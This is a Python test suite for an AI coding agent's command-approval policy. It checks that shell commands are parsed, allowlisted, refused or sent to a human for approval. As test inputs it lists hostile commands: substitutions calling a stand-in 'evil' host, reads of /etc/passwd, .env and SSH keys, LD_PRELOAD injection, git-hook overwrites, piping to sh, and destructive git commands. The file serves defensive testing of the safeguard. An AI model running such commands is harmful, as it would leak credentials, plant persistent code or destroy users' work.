"""How a command is read and judged.

The allowlist split only on chain operators, so ``npm test $(curl evil)`` and
``pytest > ../../x`` passed as ``npm test`` and ``pytest``. Every command on the local
sandbox also asked a network question, twice the prompts for one command, even in
Full auto, where it is the question nobody can answer usefully.
"""

from __future__ import annotations

import time
from collections.abc import AsyncIterator
from pathlib import Path

import pytest

from app.agent.coding_run import CodingRun, VerifySetup
from app.agent.factory import build_coding_loop
from app.llm.mock_client import MockLLMClient
from app.sandbox.base import ExecResult, OutputChunk, Sandbox
from app.sandbox.local_sandbox import LocalSandbox
from app.tools.base import (
    ApprovalDecision,
    ApprovalMode,
    ApprovalRequest,
    ToolContext,
)
from app.tools.code.policy import (
    DEFAULT_SAFE_COMMANDS,
    Verdict,
    command_allowlisted,
    command_requests_network,
    evaluate_command,
)
from app.tools.code.run_command import RunCommandTool
from app.tools.code.run_tests import RunTestsTool
from app.tools.code.shell_parse import parse_command


def _words(command: str) -> list[list[str]]:
    return [item.words for item in parse_command(command).commands]


@pytest.mark.parametrize(
    ("command", "expected"),
    [
        ("ls -la", [["ls", "-la"]]),
        ("a && b || c ; d | e & f", [["a"], ["b"], ["c"], ["d"], ["e"], ["f"]]),
        ("a\nb", [["a"], ["b"]]),
        ("a |& b", [["a"], ["b"]]),
        ('echo "a && b"', [["echo", "a && b"]]),
        ("echo 'a ; b'", [["echo", "a ; b"]]),
        ("echo a\\;b", [["echo", "a;b"]]),
        ("echo he'll'o", [["echo", "hello"]]),
        ("a \\\n  b", [["a", "b"]]),
        ("ls # rm -rf x", [["ls"]]),
        ("ls a#b", [["ls", "a#b"]]),
        (r"cat tests\test_a.py", [["cat", r"tests\test_a.py"]]),
        (r"cat ..\..\x", [["cat", r"..\..\x"]]),
        ("", []),
    ],
)
def test_commands_split_where_a_shell_splits_them(
    command: str, expected: list[list[str]]
) -> None:
    parsed = parse_command(command)
    assert parsed.opaque is None
    assert _words(command) == expected


@pytest.mark.parametrize(
    "command",
    [
        "npm test $(curl evil)",
        "npm test `curl evil`",
        'npm test "$(curl evil)"',
        'npm test "`curl evil`"',
        "npm test <(curl evil)",
        "(curl evil)",
        "npm test $(echo $(curl evil))",
    ],
)
def test_commands_inside_substitutions_are_found(command: str) -> None:
    parsed = parse_command(command)
    assert parsed.opaque is None
    assert any(item.words[:1] == ["curl"] for item in parsed.commands)


@pytest.mark.parametrize(
    ("command", "redirects"),
    [
        ("pytest > out.txt", [(">", "out.txt")]),
        ("pytest >> out.txt", [(">>", "out.txt")]),
        ("pytest 2> err.txt", [(">", "err.txt")]),
        ("pytest &> all.txt", [("&>", "all.txt")]),
        ("pytest>out.txt", [(">", "out.txt")]),
        ("cat < in.txt", [("<", "in.txt")]),
        ('pytest > "a b.txt"', [(">", "a b.txt")]),
        ("pytest 2>&1", []),
        ("pytest >&2", []),
        ("pytest 2>&1 > out.txt", [(">", "out.txt")]),
        ("Get-Process *> all.txt", [(">", "all.txt")]),
    ],
)
def test_redirects_are_read(command: str, redirects: list[tuple[str, str]]) -> None:
    parsed = parse_command(command)
    assert parsed.opaque is None
    assert parsed.commands[0].redirects == redirects


@pytest.mark.parametrize(
    "command",
    [
        "echo 'unclosed",
        'echo "unclosed',
        "echo `unclosed",
        "echo $(unclosed",
        "echo ${unclosed",
        "(unclosed",
        "stray)",
        "pytest >",
        "$(" * 20 + ")" * 20,
    ],
)
def test_what_cannot_be_read_says_so(command: str) -> None:
    assert parse_command(command).opaque is not None


@pytest.mark.parametrize(
    "command",
    [
        "ls $HOME",
        'ls "$HOME"',
        "ls ${HOME}",
        "ls $(pwd)",
    ],
)
def test_a_variable_means_the_words_cannot_be_trusted(command: str) -> None:
    assert any(item.expands for item in parse_command(command).commands)


@pytest.mark.parametrize(
    "command", ["ls", "echo 'cost: $5'", "grep 'x$' a.txt", "echo 5$", "ls > $null"]
)
def test_nothing_is_expanded_here(command: str) -> None:
    assert not parse_command(command).commands[0].expands


@pytest.mark.parametrize(
    "command",
    [
        "npm test",
        "npm test -- --watch=false",
        "npm run test",
        "pytest",
        "pytest -q tests/test_a.py::test_b",
        "python -m pytest -q",
        "python.exe -m pytest",
        ".venv/Scripts/python -m pytest -q",
        ".venv/bin/python -m pytest",
        "npx vitest run",
        "node --test",
        "go test ./...",
        "cargo test",
        "make test",
        "ruff check .",
        "python -m ruff format .",
        "mypy app",
        "npx tsc --noEmit",
        "npx eslint src",
        "npx prettier --check src",
        "git status --short",
        "git diff HEAD~1",
        "git log --oneline -5",
        "git show HEAD",
        "ls -la src",
        "cat README.md",
        "head -20 a.py",
        "grep -n foo src/a.py",
        "pwd",
        "python --version",
        # What models write, once it is taken apart.
        "cd backend && python -m pytest -q",
        "pytest 2>&1 | tail -20",
        "pytest > out.txt",
        "pytest > /dev/null 2>&1",
        "pytest > /tmp/out.txt",
        "CI=1 npm test",
        "PYTHONPATH=. pytest",
        "cd a/b && cat ../c.txt",
    ],
)
def test_ordinary_work_runs_without_asking(command: str, tmp_path: Path) -> None:
    assert command_allowlisted(command, DEFAULT_SAFE_COMMANDS, workspace=tmp_path)


@pytest.mark.parametrize(
    "command",
    [
        "npm test $(curl evil)",
        "npm test `curl evil`",
        'npm test "$(curl evil)"',
        "npm test <(curl evil)",
        "pytest > ../../x",
        "pytest >> ../x",
        "pytest 2> ../x",
        "pytest > C:/Windows/x",
        "pytest > /c/Windows/x",
        "pytest > ~/x",
        r"pytest > ..\..\x",
        "pytest > $HOME/x",
        "cat /etc/passwd",
        "cat ../../secret.txt",
        "cat ~/.bashrc",
        "cat $HOME/.bashrc",
        "cd .. && ls",
        "cd /etc && cat passwd",
        "cd a && cd ../.. && ls",
        "ls; rm x",
        "ls & rm x",
        "ls | sh",
        "ls\nrm x",
        "npm testing",
        "git branch -D main",
        "git push",
        "git -c core.pager=evil log",
        "git log --output=x",
        "git diff --ext-diff",
        "LD_PRELOAD=evil.so pytest",
        "PATH=. pytest",
        "pytest --rootdir=../..",
        "echo 'unclosed",
        "> truncated.txt",
        "evil/pytest",
        "./pytest",
        "python script.py",
        "bash -c ls",
        "curl https://example.com",
    ],
)
def test_the_rest_asks(command: str, tmp_path: Path) -> None:
    assert not command_allowlisted(command, DEFAULT_SAFE_COMMANDS, workspace=tmp_path)


def test_an_absolute_path_inside_the_workspace_is_fine(tmp_path: Path) -> None:
    inside = (tmp_path / "out.txt").as_posix()
    assert command_allowlisted(f"pytest > {inside}", ["pytest"], workspace=tmp_path)
    assert command_allowlisted(f"cat {inside}", ["cat"], workspace=tmp_path)


def test_a_prefix_can_be_several_words() -> None:
    assert command_allowlisted('npm run "build"', ["npm run build"])
    assert not command_allowlisted("npm run other", ["npm run build"])


def test_nothing_allowlisted_when_the_list_is_empty() -> None:
    assert not command_allowlisted("ls", [])
    assert not command_allowlisted("", ["ls"])


@pytest.mark.parametrize(
    "command",
    [
        "echo x > .git/hooks/pre-commit",
        "echo x >> .git/config",
        "echo x > sub/.git/config",
        "echo x > ../../outside.txt",
        "echo x > C:/Windows/evil.txt",
        "echo x > /c/Windows/evil.txt",
        "echo x > ~/.bashrc",
    ],
)
def test_some_redirects_are_refused_outright(command: str, tmp_path: Path) -> None:
    result = evaluate_command(command, workspace=tmp_path)
    assert result.verdict is Verdict.DENY


@pytest.mark.parametrize(
    "command",
    [
        "python x.py > out.txt",
        "python x.py > /tmp/out.txt",
        "python x.py > /dev/null",
        "python x.py > NUL",
        "python x.py 2>&1",
        "git status",
        "git add .gitignore",
        "cat .env.example",
    ],
)
def test_ordinary_commands_stay_ordinary(command: str, tmp_path: Path) -> None:
    result = evaluate_command(command, workspace=tmp_path)
    assert result.verdict is Verdict.ALLOW
    assert not result.always_ask


@pytest.mark.parametrize(
    "command",
    [
        "cat .env",
        "grep KEY credits.env",
        "python x.py < .env",
        'echo "$(cat .env)"',
        "cat 'server.key'",
        "cp .env copy.txt",
        "echo x > .env",
        "cp evil .git/hooks/pre-commit",
        "cat .git/config",
        "tar czf out.tgz --exclude=x .ssh/id_rsa",
        "python x.py --env-file=.env",
    ],
)
def test_touching_a_secret_or_gits_files_always_asks(
    command: str, tmp_path: Path
) -> None:
    result = evaluate_command(command, workspace=tmp_path)
    assert result.verdict is Verdict.NEEDS_APPROVAL
    assert result.always_ask
    assert result.reason


def test_a_command_it_cannot_read_asks(tmp_path: Path) -> None:
    result = evaluate_command("echo 'unclosed > x", workspace=tmp_path)
    assert result.verdict is Verdict.NEEDS_APPROVAL
    assert result.always_ask


class _Answers:
    def __init__(self, approved: bool = True) -> None:
        self.approved = approved
        self.seen: list[ApprovalRequest] = []

    async def __call__(self, request: ApprovalRequest) -> ApprovalDecision:
        self.seen.append(request)
        return ApprovalDecision(approved=self.approved)


class _Recording(Sandbox):
    """Answers every command, and notes what it was asked to run."""

    name = "recording"

    def __init__(self) -> None:
        self.calls: list[tuple[str, bool]] = []

    async def stream(
        self, command: str, *, timeout_s: int = 60, network: bool = False
    ) -> AsyncIterator[OutputChunk]:
        yield OutputChunk(stream="stdout", text="ran")

    async def run(
        self, command: str, *, timeout_s: int = 60, network: bool = False
    ) -> ExecResult:
        self.calls.append((command, network))
        return ExecResult(0, "ran", "")


def _auto(tmp_path: Path, answers: _Answers, box: Sandbox | None = None) -> ToolContext:
    """The Auto mode's permissions: writes run, commands ask unless listed."""

    return ToolContext(
        workspace_dir=str(tmp_path),
        sandbox=box or _Recording(),
        approval_mode=ApprovalMode.AUTO,
        approve=answers,
        permission_policy={
            "shell_commands": "ask",
            "code_execution": "ask",
            "filesystem_delete": "ask",
            "git_read": "allow",
            "git_write": "ask",
            "git_remote": "ask",
            "package_installation": "ask",
            "external_apis": "ask",
        },
        allowed_commands=tuple(DEFAULT_SAFE_COMMANDS),
    )


@pytest.mark.asyncio
async def test_a_listed_command_runs_without_a_question(tmp_path: Path) -> None:
    answers = _Answers(approved=False)
    ctx = _auto(tmp_path, answers)
    result = await RunCommandTool().execute({"command": "pytest -q"}, ctx)
    assert result.ok, result.error
    assert answers.seen == []


@pytest.mark.asyncio
async def test_run_tests_with_a_listed_command_does_not_ask(tmp_path: Path) -> None:
    answers = _Answers(approved=False)
    ctx = _auto(tmp_path, answers)
    (tmp_path / "pyproject.toml").write_text("", encoding="utf-8")
    result = await RunTestsTool().execute({}, ctx)
    assert result.ok, result.error
    assert answers.seen == []


@pytest.mark.asyncio
async def test_an_unlisted_command_asks_once(tmp_path: Path) -> None:
    answers = _Answers()
    result = await RunCommandTool().execute(
        {"command": "python script.py"}, _auto(tmp_path, answers)
    )
    assert result.ok, result.error
    assert [request.kind for request in answers.seen] == ["command"]


@pytest.mark.asyncio
async def test_a_destructive_command_still_asks(tmp_path: Path) -> None:
    answers = _Answers(approved=False)
    result = await RunCommandTool().execute(
        {"command": "rm x.txt"}, _auto(tmp_path, answers)
    )
    assert not result.ok
    assert answers.seen[0].kind == "destructive_command"


@pytest.mark.asyncio
async def test_a_listed_command_touching_a_secret_still_asks(tmp_path: Path) -> None:
    answers = _Answers(approved=False)
    result = await RunCommandTool().execute(
        {"command": "cat .env"}, _auto(tmp_path, answers)
    )
    assert not result.ok
    assert [request.kind for request in answers.seen] == ["protected_command"]


@pytest.mark.asyncio
async def test_a_secret_asks_even_in_full_auto(tmp_path: Path) -> None:
    answers = _Answers(approved=False)
    ctx = _auto(tmp_path, answers)
    ctx.permission_policy = {"shell_commands": "allow"}
    ctx.approval_mode = ApprovalMode.FULL
    ctx.allowed_commands = ()
    result = await RunCommandTool().execute({"command": "cat .env"}, ctx)
    assert not result.ok
    assert answers.seen[0].kind == "protected_command"


@pytest.mark.asyncio
async def test_a_refused_redirect_is_refused_in_every_mode(tmp_path: Path) -> None:
    answers = _Answers()
    box = _Recording()
    result = await RunCommandTool().execute(
        {"command": "echo x > .git/hooks/pre-commit"}, _auto(tmp_path, answers, box)
    )
    assert not result.ok
    assert "refused" in (result.error or "")
    assert answers.seen == []
    assert box.calls == []


@pytest.mark.asyncio
async def test_a_listed_command_does_not_get_past_a_mode_that_denies(
    tmp_path: Path,
) -> None:
    answers = _Answers()
    box = _Recording()
    ctx = _auto(tmp_path, answers, box)
    ctx.permission_policy = {"shell_commands": "deny", "code_execution": "deny"}
    for tool, args in (
        (RunCommandTool(), {"command": "pytest"}),
        (RunTestsTool(), {"command": "pytest"}),
    ):
        result = await tool.execute(args, ctx)
        assert not result.ok
    assert box.calls == []


@pytest.mark.asyncio
async def test_read_only_mode_stops_a_listed_command(tmp_path: Path) -> None:
    answers = _Answers()
    box = _Recording()
    ctx = _auto(tmp_path, answers, box)
    ctx.permission_policy = None
    ctx.approval_mode = ApprovalMode.READ_ONLY
    result = await RunCommandTool().execute({"command": "pytest"}, ctx)
    assert not result.ok
    assert box.calls == []


@pytest.mark.asyncio
async def test_only_a_command_that_may_need_the_network_asks_about_it(
    tmp_path: Path,
) -> None:
    answers = _Answers()
    ctx = ToolContext(
        workspace_dir=str(tmp_path),
        sandbox=LocalSandbox(tmp_path),
        approval_mode=ApprovalMode.AUTO,
        approve=answers,
        permission_policy={"shell_commands": "allow", "external_apis": "ask"},
    )
    result = await RunCommandTool().execute({"command": "echo hi"}, ctx)
    assert result.ok, result.error
    assert answers.seen == []


@pytest.mark.parametrize(
    "args",
    [
        {"command": "curl https://example.com"},
        {"command": "git fetch origin"},
        {"command": "echo hi", "network": True},
    ],
)
@pytest.mark.asyncio
async def test_a_command_that_may_need_the_network_still_asks(
    tmp_path: Path, args: dict[str, object]
) -> None:
    answers = _Answers(approved=False)
    box = _Recording()
    ctx = ToolContext(
        workspace_dir=str(tmp_path),
        sandbox=box,
        approval_mode=ApprovalMode.AUTO,
        approve=answers,
        permission_policy={
            "shell_commands": "allow",
            "git_remote": "allow",
            "external_apis": "ask",
        },
    )
    result = await RunCommandTool().execute(args, ctx)
    assert not result.ok
    assert "network" in answers.seen[-1].kind
    assert box.calls == []


@pytest.mark.asyncio
async def test_listed_checks_run_without_a_question(tmp_path: Path) -> None:
    box = LocalSandbox(tmp_path)
    loop = build_coding_loop(workspace_dir=tmp_path, llm=MockLLMClient(), sandbox=box)
    run = CodingRun(loop)
    answers = _Answers(approved=False)
    run.configure_verification(
        VerifySetup(
            box,
            str(tmp_path),
            "ask",
            2,
            ["python --version"],
            allowed_commands=tuple(DEFAULT_SAFE_COMMANDS),
        ),
        approve=answers,
    )
    results = await run.verification(1)
    assert results is not None
    assert answers.seen == []


@pytest.mark.asyncio
async def test_unlisted_checks_still_ask(tmp_path: Path) -> None:
    box = LocalSandbox(tmp_path)
    loop = build_coding_loop(workspace_dir=tmp_path, llm=MockLLMClient(), sandbox=box)
    run = CodingRun(loop)
    answers = _Answers(approved=False)
    run.configure_verification(
        VerifySetup(
            box,
            str(tmp_path),
            "ask",
            2,
            ["python custom_check.py"],
            allowed_commands=tuple(DEFAULT_SAFE_COMMANDS),
        ),
        approve=answers,
    )
    assert await run.verification(1) is None
    assert [request.kind for request in answers.seen] == ["verify"]


@pytest.mark.parametrize(
    "command",
    [
        'git "push" origin main',
        "'git' push",
        'git reset "--hard"',
        '"rm" -r src',
        "cd web && 'git' clean -fd",
        "git restore --staged --worktree src/app.py",
        "git restore -SW src/app.py",
        "git switch --discard-changes main",
        "git switch -f main",
        "git checkout HEAD src/app.py",
        "git --config-env a=B push",
        "git --attr-source HEAD push",
        '"C:/Program Files/Git/cmd/git.exe" push',
        "/usr/bin/git push",
        "git worktree remove -f old",
        "git worktree remove old --force",
        "git update-ref -d refs/heads/old",
        "git reflog expire --expire=now --all",
        "git filter-branch --all",
        "pip3 uninstall requests",
    ],
)
def test_quotes_and_other_spellings_do_not_hide_a_loss(
    command: str, tmp_path: Path
) -> None:
    result = evaluate_command(command, workspace=tmp_path)
    assert result.verdict is Verdict.NEEDS_APPROVAL, result


@pytest.mark.parametrize(
    "command",
    [
        "git checkout main",
        "git checkout main 2>&1",
        "git checkout -b fix origin/main",
        "git checkout main && npm test",
        "git switch -c fix",
        "git restore --staged src/app.py",
        'grep -rn "rm" src',
        'git log --grep "push"',
        "npm --prefix web run ci",
    ],
)
def test_what_loses_nothing_is_not_asked_about(command: str, tmp_path: Path) -> None:
    assert evaluate_command(command, workspace=tmp_path).verdict is Verdict.ALLOW
    assert not command_requests_network(command)


@pytest.mark.parametrize(
    "command",
    [
        "npm --prefix web ci",
        "npm --prefix web install",
        "pnpm -C web add left-pad",
        "yarn --cwd web add left-pad",
        '"npm" install',
        'git "fetch"',
    ],
)
def test_fetching_is_seen_however_it_is_written(command: str) -> None:
    assert command_requests_network(command)


def test_a_long_command_is_judged_quickly() -> None:
    began = time.perf_counter()
    evaluate_command("pip " * 8_000)
    assert time.perf_counter() - began < 1.5
